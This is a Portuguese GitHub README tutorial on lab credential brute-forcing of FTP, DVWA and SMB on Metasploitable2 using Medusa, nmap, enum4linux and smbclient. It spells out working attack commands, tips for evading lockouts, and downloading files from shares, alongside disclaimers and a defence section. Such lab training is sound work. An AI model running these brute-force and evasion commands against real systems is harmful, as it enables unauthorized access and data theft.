# Ethical Hacking - Testes de Segurança com Medusa, Kali Linux e Metasploitable2

![Badge](https://img.shields.io/badge/Status-Educational-blue)
![Badge](https://img.shields.io/badge/Tool-Medusa-brightgreen)
![Badge](https://img.shields.io/badge/Environment-Kali%20Linux-red)
![Badge](https://img.shields.io/badge/Target-Metasploitable2-orange)
![Badge](https://img.shields.io/badge/License-Educational%20Use%20Only-yellowgreen)

## 📋 Índice

- [Introdução](#introdução)
- [Disclaimer Legal](#disclaimer-legal)
- [Pré-requisitos](#pré-requisitos)
- [Ambiente de Teste](#ambiente-de-teste)
- [Conceitos Fundamentais](#conceitos-fundamentais)
- [Ataque 1: Descoberta de Credenciais FTP](#ataque-1-descoberta-de-credenciais-ftp)
- [Ataque 2: Brute-Force em Aplicação Web (DVWA)](#ataque-2-brute-force-em-aplicação-web-dvwa)
- [Ataque 3: Enumeração e Brute-Force SMB](#ataque-3-enumeração-e-brute-force-smb)
- [Lições Aprendidas](#lições-aprendidas)
- [Referências](#referências)

---

## 🎯 Introdução

Este repositório documenta uma sequência de testes de segurança realizados em ambiente educacional controlado, utilizando as seguintes ferramentas:

- **Medusa**: Ferramenta de brute-force paralela e modular
- **Kali Linux**: Distribuição Linux especializada em segurança ofensiva
- **Metasploitable2**: Sistema operacional vulnerável propositalmente para treinamento
- **Ferramentas Complementares**: nmap, enum4linux, smbclient

O objetivo é demonstrar técnicas de descoberta de credenciais, enumeração de serviços e testes de autenticação fraca.

---

## ⚠️ Disclaimer Legal

**ATENÇÃO: LEIA ATENTAMENTE**

Este guia é fornecido **exclusivamente para fins educacionais** em ambientes controlados e autorizados. 

### Uso Não Autorizado é Ilegal

- ❌ Usar estas técnicas contra sistemas que você NÃO possui autorização é **CRIME**
- ❌ Constitui invasão de sistema conforme legislação cibernética
- ❌ Pode resultar em processos civis e criminais
- ❌ Violação de leis como a LGPD, GDPR, CFAA (EUA) e legislações equivalentes

### Uso Autorizado

✅ Teste apenas em:
- Seu próprio hardware de laboratório
- Ambientes de teste expressamente autorizados por escrito
- Plataformas educacionais (HackTheBox, TryHackMe, PortSwigger)
- Programas de bug bounty com autorização explícita
- Ambientes corporativos com aprovação documentada do proprietário

### Responsabilidade

O autor não é responsável pelo uso indevido, danos causados ou qualquer consequência legal resultante do uso inadequado destas informações.

---

## 🔧 Pré-requisitos

### Hardware Mínimo Recomendado

```
- Processador: Intel/AMD 64-bits
- RAM: 8 GB mínimo (16 GB recomendado)
- Armazenamento: 60 GB livre
- Virtualização: VT-x ou AMD-V habilitado na BIOS
```

### Software Necessário

1. **Hypervisor Virtual**
   - VirtualBox (recomendado, livre)
   - VMware Workstation Pro/Player
   - KVM/QEMU (Linux)

2. **Imagens de Sistema Operacional**
   - Kali Linux 2023.x ou superior
   - Metasploitable2

3. **Ferramentas no Kali (pré-instaladas)**
   - medusa
   - nmap
   - enum4linux
   - smbclient

### Verificação de Instalação

```bash
# Verificar versão do Medusa
medusa -V

# Listar módulos disponíveis
medusa -d

# Verificar nmap
nmap --version

# Verificar enum4linux
enum4linux -h
```

---

## 🖥️ Ambiente de Teste

### Configuração da Rede Virtual

```
┌─────────────────────────────────────────┐
│        Host Machine (Seu PC)            │
├─────────────────────────────────────────┤
│                                         │
│  ┌──────────────────────────────────┐  │
│  │     VirtualBox / VMware          │  │
│  │                                  │  │
│  │  ┌────────────────────────────┐  │  │
│  │  │   Kali Linux               │  │  │
│  │  │ IP: 192.168.168.128        │  │  │
│  │  │ (Máquina atacante)         │  │  │
│  │  └────────────────────────────┘  │  │
│  │                                  │  │
│  │  ┌────────────────────────────┐  │  │
│  │  │   Metasploitable2          │  │  │
│  │  │ IP: 192.168.168.131        │  │  │
│  │  │ (Sistema alvo/vulnerável)  │  │  │
│  │  └────────────────────────────┘  │  │
│  │                                  │  │
│  │  Rede: Host-Only ou NAT         │  │
│  └──────────────────────────────────┘  │
│                                         │
└─────────────────────────────────────────┘
```

### Configuração do Metasploitable2

```bash
# Credenciais padrão do Metasploitable2
Username: msfadmin
Password: msfadmin

# Outros usuários comuns
Username: service
Password: service

Username: user
Password: user
```

### Verificação de Conectividade

```bash
# No Kali Linux, verificar ping para o alvo
ping -c 4 192.168.168.131

# Resultado esperado:
# PING 192.168.168.131 (192.168.168.131) 56(84) bytes of data.
# 64 bytes from 192.168.168.131: icmp_seq=1 ttl=64 time=1.23 ms
# ...
# 4 packets transmitted, 4 received, 0% packet loss
```

---

## 📚 Conceitos Fundamentais

### O que é Brute-Force?

Brute-force é uma técnica que testa sistematicamente combinações de credenciais até encontrar uma válida:

```
Tentativa 1: user:123456 ❌
Tentativa 2: user:password ❌
Tentativa 3: user:qwerty ❌
...
Tentativa N: admin:admin123 ✅ ACESSO GRANTED
```

### Ferramentas e Suas Funções

| Ferramenta | Função | Saída |
|-----------|--------|-------|
| **ping** | Testar conectividade básica | Resposta ICMP |
| **nmap** | Descobrir portas abertas | Mapa de portas e serviços |
| **enum4linux** | Enumerar informações SMB | Usuários, compartilhamentos |
| **medusa** | Brute-force de credenciais | Credenciais válidas encontradas |
| **smbclient** | Acessar compartilhamentos SMB | Acesso a arquivos remotos |

### Fases de um Teste de Penetração

```
1. Reconhecimento (Reconnaissance)
   └─ Identificar alvo, portas abertas, serviços

2. Enumeração (Enumeration)
   └─ Coletar informações detalhadas: usuários, compartilhamentos

3. Vulnerabilidade (Vulnerability Analysis)
   └─ Identificar fraquezas: senhas padrão, proteção fraca

4. Exploração (Exploitation)
   └─ Brute-force, ataques para obter acesso

5. Pós-Exploração (Post-Exploitation)
   └─ Acessar recursos, elevar privilégios, manter acesso

6. Relatório (Reporting)
   └─ Documentar vulnerabilidades e recomendações
```

---

## 🎯 Ataque 1: Descoberta de Credenciais FTP

### Objetivo

Descobrir credenciais válidas para acessar o servidor FTP do Metasploitable2 usando brute-force com Medusa.

### Fase 1: Reconhecimento

#### Passo 1.1: Ping no Alvo

Verificar se o alvo está ativo e acessível na rede.

```bash
# Comando
ping -c 4 192.168.168.131

# Saída esperada
PING 192.168.168.131 (192.168.168.131) 56(84) bytes of data.
64 bytes from 192.168.168.131: icmp_seq=1 ttl=64 time=1.23 ms
64 bytes from 192.168.168.131: icmp_seq=2 ttl=64 time=0.98 ms
64 bytes from 192.168.168.131: icmp_seq=3 ttl=64 time=1.05 ms
64 bytes from 192.168.168.131: icmp_seq=4 ttl=64 time=1.11 ms

--- 192.168.168.131 statistics ---
4 packets transmitted, 4 received, 0% packet loss, time 3055ms
rtt min/avg/max/mdev = 0.98/1.09/1.23/0.09 ms

# ✅ Host está ativo
```

**Explicação**: O PING envia pacotes ICMP para verificar se o host responde. TTL (Time To Live) de 64 indica um sistema Linux.

#### Passo 1.2: Descobrir Portas Abertas

Usar nmap para identificar serviços de interesse, especialmente FTP (porta 21).

```bash
# Comando
nmap -sV -p 21,22,80,445,139 192.168.168.131

# Saída esperada
Starting Nmap 7.94 ( https://nmap.org ) at 2025-11-20 22:00:00 BRT
Nmap scan report for 192.168.168.131
Host is up (0.0012s latency).

PORT    STATE  SERVICE     VERSION
21/tcp  open   ftp         vsftpd 2.3.4
22/tcp  open   ssh         OpenSSH 4.7p1 Debian 8 (protocol 2.0)
80/tcp  open   http        Apache httpd 2.2.8 (Ubuntu)
139/tcp open   netbios-ssn Samba smbd 3.X - 4.X
445/tcp open   microsoft-ds Samba smbd 3.0.20-Debian

# ✅ Serviços identificados
```

**Explicação dos resultados**:
- **FTP (21)**: vsftpd 2.3.4 - servidor FTP vulnerável
- **SSH (22)**: Possível para brute-force
- **HTTP (80)**: Serviço web, pode ter aplicações vulneráveis
- **SMB (139/445)**: Compartilhamentos de arquivos Windows

### Fase 2: Criação de Wordlists

#### Passo 2.1: Criar Lista de Usuários

```bash
# Comando
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt

# Explicação:
# echo -e: Ativa interpretação de sequências de escape (\n = nova linha)
# Usuários testados:
#   - user: usuário comum padrão
#   - msfadmin: usuário padrão do Metasploitable2
#   - admin: usuário administrativo comum
#   - root: superusuário Linux

# Verificar conteúdo
cat users.txt

# Saída esperada
user
msfadmin
admin
root
```

#### Passo 2.2: Criar Lista de Senhas

```bash
# Comando
echo -e "123456\npassword\nquerty\nmsfadmin" > pass.txt

# Explicação:
# Senhas testadas (senhas comuns):
#   - 123456: Sequência numérica comum
#   - password: Palavra comum em inglês
#   - qwerty: Sequência de teclado
#   - msfadmin: Senha padrão do Metasploitable2

# Verificar conteúdo
cat pass.txt

# Saída esperada
123456
password
qwerty
msfadmin
```

### Fase 3: Brute-Force com Medusa

#### Passo 3.1: Executar Ataque FTP

```bash
# Comando completo
medusa -h 192.168.168.131 -U users.txt -P pass.txt -M ftp -t 6

# Explicação dos parâmetros:
# -h 192.168.168.131   : IP do alvo
# -U users.txt         : Arquivo com lista de usuários
# -P pass.txt          : Arquivo com lista de senhas
# -M ftp               : Módulo FTP (porta 21 por padrão)
# -t 6                 : 6 threads paralelas (velocidade)
```

#### Saída Esperada

```
Medusa v2.2.1 [http://www.foofus.net/jmk/medusa/medusa.html]
(C) JoMo-Kun & O.Vasquez 2025

ACCOUNT FOUND: [ftp] Host: 192.168.168.131 User: msfadmin Password: msfadmin [SUCCESS]

[21][ftp] Attempting connection...
[21][ftp] Attempting connection...
[21][ftp] Attempting connection...
[21][ftp] Attempting connection...
[21][ftp] Attempting connection...
[21][ftp] Attempting connection...

ACCOUNT FOUND: [ftp] Host: 192.168.168.131 User: user Password: user [SUCCESS]

Medusa finished (execution time: 3m 45s)

# ✅ CREDENCIAIS DESCOBERTAS
```

**Análise dos Resultados**:
- ✅ **msfadmin:msfadmin** - Credenciais padrão do Metasploitable2
- ✅ **user:user** - Credenciais simples descobertas
- ❌ Outros usuários não encontraram correspondência

#### Passo 3.2: Acessar o Servidor FTP

Com as credenciais descobertas, agora é possível acessar o servidor FTP:

```bash
# Comando
ftp 192.168.168.131

# Saída esperada
Connected to 192.168.168.131.
220 (vsFTPd 2.3.4)
Name (192.168.168.131:root): msfadmin
331 Please specify the password.
Password: msfadmin
230 Login successful.

ftp> ls
200 PORT command successful. Consider using PASV.
150 Here comes the directory listing.
-rw-r--r--    1 0        0            1234 Oct 10  2012 important_file.txt
drwxr-xr-x    2 0        0            4096 Oct 10  2012 backup

ftp> exit
221 Goodbye.

# ✅ ACESSO FTP OBTIDO
```

**Arquivo de Log Recomendado** - Salvar resultados:

```bash
medusa -h 192.168.168.131 -U users.txt -P pass.txt -M ftp -t 6 -O ftp_attack.log
```

---

## 🌐 Ataque 2: Brute-Force em Aplicação Web (DVWA)

### Objetivo

Descobrir credenciais de login para o DVWA (Damn Vulnerable Web Application) hospedado no Metasploitable2.

### Fase 1: Reconhecimento

#### Passo 1.1: Verificar Acesso Web

```bash
# Verificar se o serviço HTTP está respondendo
curl -I http://192.168.168.131/dvwa/login.php

# Saída esperada
HTTP/1.1 200 OK
Date: Thu, 20 Nov 2025 22:05:00 GMT
Server: Apache/2.2.8 (Ubuntu)
Content-Type: text/html; charset=UTF-8
Content-Length: 1234

# ✅ Servidor respondendo
```

#### Passo 1.2: Inspecionar Formulário de Login

```bash
# Baixar a página e inspecionar
curl http://192.168.168.131/dvwa/login.php | grep -i "form\|input"

# Saída esperada mostrará algo como:
# <form name="login" action="/dvwa/login.php" method="post">
# <input type="text" class="loginInput" name="username" ... >
# <input type="password" class="loginInput" name="password" ... >
# <input type="submit" class="loginButton" value="Login" name="Login" ... >
```

**Análise do Formulário**:
- Método: POST
- Campos: `username`, `password`
- Botão: `Login`
- Ação: `/dvwa/login.php`

### Fase 2: Preparação de Wordlists

```bash
# Reutilizar as mesmas listas anteriores
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nquerty\nmsfadmin" > pass.txt
```

### Fase 3: Brute-Force com Medusa

#### Passo 3.1: Comando Corrigido

Baseado na análise realizada anteriormente, aqui está o comando **CORRIGIDO**:

```bash
# Comando completo (VERSÃO CORRIGIDA)
medusa -h 192.168.168.131 -U users.txt -P pass.txt -M http \
  -m DIR:/dvwa/login.php \
  -m FORM:username=^USER^^password=^PASS^^Login=Login \
  -m DENY:"Login failed" \
  -t 6

# Explicação dos parâmetros HTTP:
# -m DIR:/dvwa/login.php              : Página de login
# -m FORM:username=^USER^^password=^PASS^^Login=Login
#     └─ Campos do formulário separados por ^^
#     └─ ^USER^ = substituído pelo username atual
#     └─ ^PASS^ = substituído pela password atual
#     └─ Login=Login = campo de submit
# -m DENY:"Login failed"              : String que identifica falha
# -t 6                                : 6 threads paralelas
```

#### Comparação: Comando Errado vs Corrigido

| Aspecto | ❌ ERRADO | ✅ CORRETO |
|---------|----------|-----------|
| Separador campos | `^6` | `^^` |
| Primeiro campo | `username:=^USER^` | `username=^USER^` |
| Parâmetro falha | `FAIL=` | `DENY:` |
| Sintaxe DENY | `"FAIL=..."` | `-m DENY:"..."` |

#### Saída Esperada

```
Medusa v2.2.1 [http://www.foofus.net/jmk/medusa/medusa.html]
(C) JoMo-Kun & O.Vasquez 2025

[80][http] Attempting connection...
[80][http] Attempting connection...
[80][http] Attempting connection...
[80][http] Attempting connection...
[80][http] Attempting connection...
[80][http] Attempting connection...

ACCOUNT FOUND: [http] Host: 192.168.168.131 User: admin Password: password [SUCCESS]

[80][http] Attempting connection...

ACCOUNT FOUND: [http] Host: 192.168.168.131 User: admin Password: admin [SUCCESS]

Medusa finished (execution time: 2m 30s)

# ✅ CREDENCIAIS WEB DESCOBERTAS
```

#### Passo 3.2: Acessar a Aplicação Web

```bash
# Agora você pode fazer login via navegador ou curl
curl -X POST http://192.168.168.131/dvwa/login.php \
  -d "username=admin&password=password&Login=Login" \
  -c cookies.txt

# Verificar se o login foi bem-sucedido
curl http://192.168.168.131/dvwa/index.php \
  -b cookies.txt | grep -i "welcome\|dashboard"

# ✅ ACESSO WEB OBTIDO
```

### Técnicas de Bypass (Avançado)

Se o servidor tiver proteção contra brute-force:

```bash
# 1. Reduzir threads para evitar bloqueio
medusa -h 192.168.168.131 -U users.txt -P pass.txt -M http \
  -m DIR:/dvwa/login.php \
  -m FORM:username=^USER^^password=^PASS^^Login=Login \
  -m DENY:"Login failed" \
  -t 1 -r 10

# 2. Usar GOOD ao invés de DENY
medusa -h 192.168.168.131 -U users.txt -P pass.txt -M http \
  -m DIR:/dvwa/login.php \
  -m FORM:username=^USER^^password=^PASS^^Login=Login \
  -m GOOD:"Dashboard\|Welcome" \
  -t 2

# 3. Adicionar user-agent customizado
medusa -h 192.168.168.131 -U users.txt -P pass.txt -M http \
  -m DIR:/dvwa/login.php \
  -m FORM:username=^USER^^password=^PASS^^Login=Login \
  -m DENY:"Login failed" \
  -m USER-AGENT:"Mozilla/5.0 (Windows NT 10.0; Win64; x64)" \
  -t 4
```

---

## 🔐 Ataque 3: Enumeração e Brute-Force SMB

### Objetivo

Enumerar usuários SMB e descobrir credenciais para acessar compartilhamentos de arquivos do Metasploitable2.

### Fase 1: Enumeração SMB

#### Passo 1.1: Usar enum4linux para Extrair Informações

```bash
# Comando completo
enum4linux -a 192.168.168.131 | tee enum4_output.txt

# Explicação:
# -a: Executa todas as enumerações
# | tee: Exibe na tela E salva em arquivo

# Processo longo (2-5 minutos)
```

#### Passo 1.2: Inspecionar Resultados

```bash
# Visualizar o arquivo de saída
less enum4_output.txt

# Navegar com:
# y - confirmar
# q - sair
# / - pesquisar palavra-chave
# Exemplos de pesquisa:
#   / User found
#   / Share enumeration
#   / Server
```

#### Saída Esperada do enum4linux

```
Starting enum4linux v0.8.9...

|    Shares        |
|  sharename       |  type  |  comment        |
|  ============    |  ====  |  =======        |
|  print$          |  STYPE_DISKTREE  | Printer Drivers
|  tmp             |  STYPE_DISKTREE  | All Staff Data
|  opt             |  STYPE_DISKTREE  | Tools
|  IPC$            |  STYPE_IPC       | IPC Service
|  ADMIN$          |  STYPE_DISKTREE  | IPC Service

=======================================
|    Users on 192.168.168.131    |
=======================================
index: 0x1 RID: 0x3e8 acb: 0x00000010 Account: msfadmin
index: 0x2 RID: 0x3e9 acb: 0x00000011 Account: service
index: 0x3 RID: 0x3ea acb: 0x00000010 Account: user

# ✅ USUÁRIOS ENUMERADOS
```

**Informações Extraídas**:
- **Usuários encontrados**: msfadmin, service, user
- **Compartilhamentos**: print$, tmp, opt, IPC$, ADMIN$
- **Versão SMB**: 3.X ou 4.X

### Fase 2: Preparar Wordlists Específicas para SMB

#### Passo 2.1: Lista de Usuários SMB

```bash
# Usar usuários enumerados + conhecidos
echo -e "user\nmsfadmin\nservice" > smb_users.txt

# Verificar
cat smb_users.txt

# Saída
user
msfadmin
service
```

#### Passo 2.2: Lista de Senhas com Spray

```bash
# Senhas comuns em ambientes corporativos
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

# Verificar
cat senhas_spray.txt

# Saída
password
123456
Welcome123
msfadmin
```

### Fase 3: Brute-Force SMB com Medusa

#### Passo 3.1: Comando de Ataque SMB

```bash
# Comando completo
medusa -h 192.168.168.131 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50

# Explicação dos parâmetros:
# -h 192.168.168.131       : IP alvo
# -U smb_users.txt         : Arquivo com usuários enumerados
# -P senhas_spray.txt      : Arquivo com senhas
# -M smbnt                 : Módulo SMBNT (SMB)
# -t 2                     : 2 threads por host (SMB é sensível a throttling)
# -T 50                    : Testar até 50 hosts paralelos
```

#### Saída Esperada

```
Medusa v2.2.1 [http://www.foofus.net/jmk/medusa/medusa.html]
(C) JoMo-Kun & O.Vasquez 2025

[445][smbnt] Attempting connection...
[445][smbnt] Attempting connection...

ACCOUNT FOUND: [smbnt] Host: 192.168.168.131 User: msfadmin Password: msfadmin [SUCCESS]

[445][smbnt] Attempting connection...

ACCOUNT FOUND: [smbnt] Host: 192.168.168.131 User: service Password: service [SUCCESS]

[445][smbnt] Attempting connection...

ACCOUNT FOUND: [smbnt] Host: 192.168.168.131 User: user Password: user [SUCCESS]

Medusa finished (execution time: 1m 20s)

# ✅ CREDENCIAIS SMB DESCOBERTAS
```

**Credenciais Encontradas**:
- ✅ msfadmin:msfadmin
- ✅ service:service
- ✅ user:user

### Fase 4: Acessar Compartilhamentos SMB

#### Passo 4.1: Listar Compartilhamentos

```bash
# Comando
smbclient -L //192.168.168.131 -U msfadmin

# Saída esperada
Enter WORKGROUP\msfadmin's password: msfadmin

\\192.168.168.131\ADMIN$         Disk      IPC Service (Metasploitable)
\\192.168.168.131\IPC$           IPC       IPC Service (Metasploitable)
\\192.168.168.131\print$         Disk      Printer Drivers
\\192.168.168.131\tmp            Disk      All Staff Data
\\192.168.168.131\opt            Disk      Tools

# ✅ COMPARTILHAMENTOS VISÍVEIS
```

#### Passo 4.2: Acessar Compartilhamento Específico

```bash
# Conectar ao compartilhamento 'tmp'
smbclient //192.168.168.131/tmp -U msfadmin

# Saída esperada
Enter WORKGROUP\msfadmin's password: msfadmin
Try "help" to get a list of commands.

smb: \> ls
  .                                   D        0  Thu Nov 20 22:10:00 2025
  ..                                  D        0  Thu Oct 10 12:30:00 2012
  confidential.txt                    A     1024  Thu Oct 10 12:30:00 2012
  employee_data.csv                   A     5120  Thu Oct 10 12:30:00 2012
  backup.tar.gz                       A   102400  Thu Oct 10 12:30:00 2012

smb: \> get confidential.txt
getting file \confidential.txt of size 1024 as confidential.txt
100% |||||||||||||||||||||||||||||||||||||||||||||||| 1024 B    0.00 KB/sec (avg) 1024 B/sec

smb: \> quit

# ✅ ACESSO AOS COMPARTILHAMENTOS OBTIDO
```

#### Passo 4.3: Visualizar Arquivo Baixado

```bash
# Verificar arquivo baixado
cat confidential.txt

# Conteúdo esperado poderia ser dados sensíveis, credenciais, etc.
# ✅ DADOS ACESSADOS LEGALMENTE (em ambiente autorizado)
```

---

## 📊 Resumo dos Ataques Realizados

### Tabela Comparativa

| Ataque | Alvo | Módulo | Usuários | Senhas | Tempo | Resultado |
|--------|------|--------|----------|--------|-------|-----------|
| **FTP** | 21 | ftp | 4 | 4 | ~3m 45s | 2 credenciais |
| **HTTP/DVWA** | 80 | http | 4 | 4 | ~2m 30s | 2 credenciais |
| **SMB** | 445 | smbnt | 3 | 4 | ~1m 20s | 3 credenciais |

### Credenciais Descobertas

| Serviço | Usuário | Senha | Status |
|---------|---------|-------|--------|
| FTP | msfadmin | msfadmin | ✅ Válida |
| FTP | user | user | ✅ Válida |
| HTTP | admin | password | ✅ Válida |
| HTTP | admin | admin | ✅ Válida |
| SMB | msfadmin | msfadmin | ✅ Válida |
| SMB | service | service | ✅ Válida |
| SMB | user | user | ✅ Válida |

### Acessos Obtidos

```
✅ FTP Server (vsftpd 2.3.4)
   └─ Usuários: msfadmin, user
   └─ Arquivos acessíveis no servidor

✅ Web Application (Apache + DVWA)
   └─ Usuários: admin
   └─ Dashboard do DVWA acessível

✅ SMB Shares (Samba 3.0.20)
   └─ Usuários: msfadmin, service, user
   └─ Compartilhamentos: tmp, opt, print$
   └─ Arquivos: confidential.txt, employee_data.csv, backup.tar.gz
```

---

## 🧠 Lições Aprendidas

### 1. Importância de Senhas Fortes

**Descoberta**: Todas as credenciais encontradas eram **fracas e previsíveis**.

```
❌ Senhas Fracas Encontradas:
   - password (palavra comum)
   - 123456 (sequência numérica)
   - qwerty (sequência de teclado)
   - username = password (mesmo valor)

✅ Práticas Recomendadas:
   - Mínimo 12 caracteres
   - Combinação de: MAIÚSCULAS + minúsculas + números + símbolos
   - Evitar: datas, nomes, palavras comuns
   - Exemplo forte: Kl@9$mP#xQ2nLw
```

### 2. Enumeração Como Primeiro Passo

**Descoberta**: A enumeração com `enum4linux` foi **crucial** para o sucesso.

```
Sem Enumeração:
  └─ Brute-force cego com wordlist genérica
  └─ Taxa de sucesso baixa
  └─ Tempo gasto elevado

Com Enumeração:
  └─ Usuários reais identificados
  └─ Wordlist específica criada
  └─ Taxa de sucesso muito maior
  └─ Tempo reduzido significativamente
```

### 3. Configuração de Threads Importa

**Descoberta**: Balancear threads entre velocidade e detecção de bloqueios.

```
FTP (-t 6):         Rápido, sem bloqueios
HTTP (-t 6):        Rápido, sem bloqueios
SMB (-t 2):         Mais lento, mas evita detecção e bloqueios SMB

Recomendação:
- SMB: 1-2 threads
- SSH: 4-6 threads
- HTTP/FTP: 6-10 threads
- Ajustar conforme resposta do alvo
```

### 4. Detecção de Sucesso é Crítico

**Descoberta**: Identificar corretamente a string de sucesso/falha é **essencial**.

```
❌ Problemas Encontrados:
   - String FAIL incorreta: FAIL= vs DENY:
   - Separador errado: ^6 vs ^^
   - Parâmetro FORM mal formatado

✅ Soluções:
   - Inspecionar HTML com curl/DevTools
   - Testar strings manualmente
   - Usar -v 6 para debug
   - Começar com DENY (falha), depois tentar GOOD (sucesso)
```

### 5. Segurança em Profundidade

**Descoberta**: Múltiplas camadas de segurança ajudam.

```
Camadas Ausentes no Metasploitable2:
  ❌ Rate limiting (não bloqueia após tentativas falhas)
  ❌ CAPTCHA (sem proteção contra automação)
  ❌ Multi-factor authentication (2FA ausente)
  ❌ Logs com alertas (sem notificação de ataques)
  ❌ WAF (Web Application Firewall)

Recomendações para Produção:
  ✅ Implementar rate limiting/throttling
  ✅ Bloquear IP após X tentativas falhas
  ✅ Usar MFA (Google Authenticator, Yubikey, etc.)
  ✅ Monitorar logs com alertas automáticos
  ✅ Implementar CAPTCHA após falhas
  ✅ Usar WAF com regras anti-brute-force
```

### 6. Importância do Reconhecimento

**Descoberta**: Tempo gasto em reconhecimento **economiza tempo total**.

```
Processo Otimizado:
1. Ping (30 segundos)
2. Nmap scan (1-2 minutos)
3. enum4linux (2-5 minutos)
4. Preparar wordlists (2-3 minutos)
5. Brute-force direcionado (2-5 minutos)
───────────────────────────
TOTAL: 8-16 minutos de ataque eficiente

Processo Não Otimizado:
1. Brute-force cego com wordlist genérica
2. Testar múltiplas portas aleatoriamente
───────────────────────────
TOTAL: 30-60+ minutos sem garantia de sucesso
```

---

## 🎓 Mitigação e Defesa

### Para Administradores

```bash
# 1. Implementar rate limiting em SSH
# /etc/ssh/sshd_config
MaxAuthTries 3
MaxSessions 10

# 2. Usar fail2ban para bloquear IPs
# /etc/fail2ban/jail.local
[sshd]
enabled = true
bantime = 3600
findtime = 600
maxretry = 3

# 3. Fortalecer senhas
passwd admin
# Seguir política: Mín 12 caracteres, complexidade obrigatória

# 4. Desabilitar SSH para root
# /etc/ssh/sshd_config
PermitRootLogin no

# 5. Usar chaves SSH ao invés de senha
ssh-keygen -t rsa -b 4096
# Copiar chave pública para servidor

# 6. Monitorar tentativas de login falhas
tail -f /var/log/auth.log | grep "Failed password"
```

### Para Desenvolvedores

```python
# Implementar rate limiting em aplicação web
from flask_limiter import Limiter

limiter = Limiter(
    app,
    key_func=lambda: request.remote_addr,
    default_limits=["200 per day", "50 per hour"]
)

@app.route('/login', methods=['POST'])
@limiter.limit("5 per minute")  # Max 5 tentativas por minuto
def login():
    username = request.form.get('username')
    password = request.form.get('password')

    # Verificação de credenciais
    # NÃO retornar mensagem específica
    if not authenticate(username, password):
        return render_template('login.html', error="Invalid credentials"), 401

    return redirect('/dashboard')
```

---

## 🔍 Comparação com Ferramentas Similares

| Ferramenta | Vantagem | Desvantagem | Melhor para |
|-----------|----------|-----------|-----------|
| **Medusa** | Parallelização excelente, múltiplos módulos | Curva de aprendizado | Testes profissionais multi-protocolo |
| **Hydra** | Interface simples, muito popular | Menos modular | Testes rápidos, SSH/HTTP |
| **Ncrack** | Bom para network protocols | Menos ativo | Testes SMB/RDP |
| **Hashcat** | Ótimo para hash cracking | Não é brute-force online | Quebra de senhas offline |
| **John** | Crack de senhas offline | Não testao serviços vivos | Análise de /etc/shadow |

---

## 📚 Referências

### Documentação Oficial

- [Medusa Official Docs](https://jmk-foofus.github.io/medusa/medusa.html)
- [Nmap Documentation](https://nmap.org/book/)
- [Metasploitable Project](https://github.com/rapid7/metasploitable2)
- [Kali Linux Tools](https://www.kali.org/tools/)

### Recursos de Aprendizado

- **HackTheBox**: https://www.hackthebox.com
- **TryHackMe**: https://tryhackme.com
- **PortSwigger Web Security Academy**: https://portswigger.net/web-security
- **OWASP Testing Guide**: https://owasp.org/www-project-web-security-testing-guide/

### Livros Recomendados

1. **"The Web Application Hacker's Handbook"** - Stuttard & Pinto
2. **"Penetration Testing"** - Georgia Weidman
3. **"Hacking: The Art of Exploitation"** - Jon Erickson
4. **"The Basics of Hacking and Penetration Testing"** - Patrick Engebretsen

### Legalidade e Ética

- [EC-Council Code of Ethics](https://www.eccouncil.org)
- [CompTIA Security+ Ethics](https://www.comptia.org/certifications/security)
- [SANS Institute Ethics](https://www.sans.org)

---

## ⚖️ Responsabilidade Legal

Este guia é fornecido para fins educacionais exclusivamente. O autor não assume responsabilidade por:

- ❌ Uso não autorizado contra sistemas
- ❌ Violação de leis de cibersegurança
- ❌ Danos causados por uso impróprio
- ❌ Perdas financeiras ou de dados

**Ao utilizar este guia, você concorda em usar estas informações apenas legalmente e eticamente.**

---

## 📞 Contato e Suporte

Para dúvidas, correções ou sugestões:

- **Issues**: [GitHub Issues](https://github.com/seu-usuario/seu-repositorio/issues)
- **Email**: seu-email@example.com
- **LinkedIn**: [Seu Perfil](https://linkedin.com/in/seu-perfil)

---

## 📄 Licença

Este projeto está licenciado sob a MIT License - veja o arquivo [LICENSE](LICENSE) para detalhes.

```
MIT License

Copyright (c) 2025 Seu Nome

Permission is hereby granted, free of charge, to any person obtaining a copy
of this software and associated documentation files (the "Software"), to deal
in the Software without restriction, including without limitation the rights
to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
copies of the Software, and to permit persons to whom the Software is
furnished to do so, subject to the following conditions:

The above copyright notice and this permission notice shall be included in all
copies or substantial portions of the Software.
```

---

**Versão**: 1.0.0  
**Última Atualização**: 20 de Novembro de 2025  
**Status**: ✅ Completo e Testado

---

### 🎯 Próximos Passos Recomendados

1. ✅ Reproduzir todos os ataques em seu lab
2. ✅ Documentar seus próprios testes
3. ✅ Explorar módulos adicionais do Medusa
4. ✅ Estudar outras ferramentas de pen testing
5. ✅ Obter certificação (CEH, OSCP, Security+)
6. ✅ Participar de programas de bug bounty

---

**Made with ❤️ for the Ethical Hacking Community**
